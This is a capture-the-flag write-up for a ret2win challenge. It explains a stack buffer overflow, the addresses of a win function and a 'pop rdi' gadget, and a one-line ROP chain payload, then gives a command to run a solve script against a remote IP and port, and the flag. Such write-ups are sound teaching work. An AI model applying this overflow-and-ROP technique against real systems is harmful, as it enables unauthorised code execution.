# Shadow Gate

## Category
PWN (Binary Exploitation — ret2win)

## Summary
The authorization prompt reads the code with `read(0, buf, 0x200)` into an
`0x50`-byte stack buffer, giving a classic stack buffer overflow. The binary is
non-PIE, has no stack canary, and contains a hidden `win`-style function at
`0x4012c9` that opens `/flag.txt` and prints the flag — but only if its first
argument (`RDI`) equals the magic value `0xc0ffee42`. A short ROP chain using
the `pop rdi; ret` gadget at `0x4013cc` satisfies the check and prints the flag.
An extra `ret` is prepended to keep the stack 16-byte aligned for the libc calls
inside the win function.

## Steps
1. Triage the binary: `file`, `strings`, and `objdump` revealed a stripped,
   non-PIE x86-64 ELF with no canary (`No canary found`, `NX enabled`, `No PIE`).
2. Located the vulnerable function at `0x4013d1`: it reads up to `0x200` bytes
   into a `0x50`-byte buffer (`rbp-0x50`), overflowing the saved return address.
3. Found the win function at `0x4012c9`, which requires `RDI == 0xc0ffee42` to
   print the flag from `/flag.txt`.
4. Found the `pop rdi; ret` gadget at `0x4013cc` and a lone `ret` at `0x4013cd`.
5. Built the ROP chain:
   ```
   0x58 * 'A'  + p64(0x4013cc) + p64(0xc0ffee42) + p64(0x4013cd) + p64(0x4012c9)
   ```
6. Ran the exploit against the remote service to retrieve the flag.

## Reproduce
```bash
python3 solve.py --host 141.148.200.229 --port 9001
```

## Flag
Null0rigin{sh4d0w_g4t3_br34ch3d_n1c3_0v3rfl0w}
